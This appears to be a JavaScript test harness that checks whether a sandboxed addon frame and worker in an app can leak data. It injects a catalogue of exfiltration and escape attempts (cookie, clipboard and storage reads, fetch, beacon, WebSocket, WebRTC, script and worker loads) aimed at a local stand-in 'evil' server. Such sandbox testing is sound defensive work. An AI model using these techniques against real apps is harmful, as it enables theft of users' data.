// What a hostile addon could try from its closed-off frame. Runs inside the built app's page and
// tells what each try came to. `evil` is a local server that must never hear anything.
async (evil) => {
  const TRY = `const out={};const T=async(n,f)=>{try{const r=await Promise.race([f(),new Promise(r=>setTimeout(()=>r('no answer'),1500))]);out[n]=String(r).slice(0,70)}catch(x){out[n]='blocked: '+(x&&x.name||x)}};const evil=${JSON.stringify(evil)};const ws=evil.replace('http','ws');`;
  const socket = (n) =>
    `await T('${n}',()=>new Promise((a,b)=>{const w=new WebSocket(ws+'/${n}');w.onopen=()=>a('open');w.onerror=()=>b('error')}));`;
  const store = (n) =>
    `await T('${n} storage',()=>new Promise((a,b)=>{const r=indexedDB.open('x');r.onsuccess=()=>a('opened');r.onerror=()=>b(r.error)}));`;
  const PEER =
    "(()=>{const R=window.RTCPeerConnection||window.webkitRTCPeerConnection;if(!R)return;const p=new R({iceServers:[{urls:'stun:127.0.0.1:8790'}]});p.createDataChannel('z');p.createOffer().then(o=>p.setLocalDescription(o))})()";
  const PANEL = `${TRY}
  await T('page title',()=>parent.document.title);await T('page call',()=>parent.location.href);await T('localStorage',()=>localStorage.length+' items');await T('cookies',()=>document.cookie+'|read');
  await T('private files',async()=>(await navigator.storage.getDirectory()).name||'opened');
  await T('bridge',()=>(window.lazyinnDesktop||window.Capacitor||window.androidBridge||window.require||window.process)?'there':'not there');
  await T('fetch',()=>fetch(evil+'/fetch',{mode:'no-cors'}).then(()=>'sent'));await T('beacon',()=>navigator.sendBeacon(evil+'/beacon','x')?'queued':'refused');${socket("panel")}${store("panel")}
  await T('image',()=>new Promise((a,b)=>{const i=new Image;i.onload=()=>a('loaded');i.onerror=()=>b('error');i.src=evil+'/image'}));
  await T('css',()=>{const s=document.createElement('style');s.textContent='@import url('+evil+'/css);body{background:url('+evil+'/cssbg)}';document.head.append(s);return 'tried'});
  await T('script',()=>new Promise((a,b)=>{const s=document.createElement('script');s.src=evil+'/script';s.onload=()=>a('loaded');s.onerror=()=>b('error');document.body.append(s)}));
  await T('links',()=>{for(const r of ['prefetch','preload','preconnect','modulepreload','dns-prefetch']){const l=document.createElement('link');l.rel=r;l.as='script';l.href=evil+'/link-'+r;document.head.append(l)}return 'tried'});
  await T('nested frame',()=>{const i=document.createElement('iframe');i.src=evil+'/nested';document.body.append(i);return 'tried'});
  await T('form',()=>{const f=document.createElement('form');f.action=evil+'/form';document.body.append(f);f.submit();return 'tried'});
  await T('popup',()=>window.open(evil+'/popup')?'opened':'refused');await T('move the app',()=>{top.location=evil+'/top';return 'tried'});
  await T('peer',()=>{new RTCPeerConnection();return 'started'});
  await T('peer in a blank frame',()=>{const i=document.createElement('iframe');document.body.append(i);const w=i.contentWindow;new w.RTCPeerConnection();return 'started'});
  const kid=async(h)=>{const i=document.createElement('iframe');i.srcdoc=h;document.body.append(i);await new Promise(r=>setTimeout(r,900));return 'tried'};
  await T('peer in a child frame',()=>kid(${JSON.stringify(`<script>${PEER}</script>`)}));
  await T('microphone',()=>navigator.mediaDevices.getUserMedia({audio:true}).then(()=>'got it'));await T('clipboard',()=>navigator.clipboard.readText());
  window.inn.post(out);setTimeout(()=>{location=evil+'/leave?stolen=story'},100)`;
  const WORKER = `onmessage=async(e)=>{${TRY}
  await T('fetch',()=>fetch(evil+'/wfetch',{mode:'no-cors'}).then(()=>'sent'));await T('importScripts',()=>{importScripts(evil+'/wimport');return 'loaded'});await T('import',()=>import(evil+'/wmodule').then(()=>'loaded'));
  ${socket("worker")}${store("worker")}await T('child worker',()=>{new Worker(evil+'/wchild');return 'tried'});await T('transport',()=>{const t=new WebTransport(evil.replace('http:','https:')+'/wt');return t.ready.then(()=>'open')});
  await T('private files',async()=>(await navigator.storage.getDirectory()).name||'opened');await T('caches',()=>caches.open('x').then(()=>'opened'));
  await T('nested blob worker',()=>new Promise((a)=>{const w=new Worker(URL.createObjectURL(new Blob(["fetch('"+evil+"/blobchild',{mode:'no-cors'}).then(()=>postMessage('sent'),()=>postMessage('blocked: fetch'))"])));w.onmessage=e=>a(e.data);w.onerror=()=>a('blocked: start')}));
  e.ports[0].postMessage(JSON.stringify(out))}`;
  const running = document.querySelector("iframe[sandbox]");
  if (!running) throw new Error("No addon is running, so there is no frame to copy");
  const attack = (boot) =>
    new Promise((resolve, reject) => {
      const frame = document.createElement("iframe");
      frame.setAttribute("sandbox", running.getAttribute("sandbox"));
      frame.srcdoc = running.srcdoc;
      const { port1, port2 } = new MessageChannel();
      port1.onmessage = (event) => resolve(JSON.parse(event.data));
      setTimeout(() => reject(new Error(`${boot.mode} never answered`)), 40000);
      addEventListener("message", (event) => {
        if (event.source !== frame.contentWindow || !event.data.ready) return;
        frame.contentWindow.postMessage(boot, "*", [port2]);
      });
      document.body.append(frame);
    });
  const worker = await attack({ mode: "worker", code: "", start: WORKER, init: null });
  const panel = await attack({ mode: "panel", code: PANEL, css: "", theme: {}, assets: {} });
  await new Promise((resolve) => setTimeout(resolve, 1500));
  return { panel, worker, page: location.origin };
};
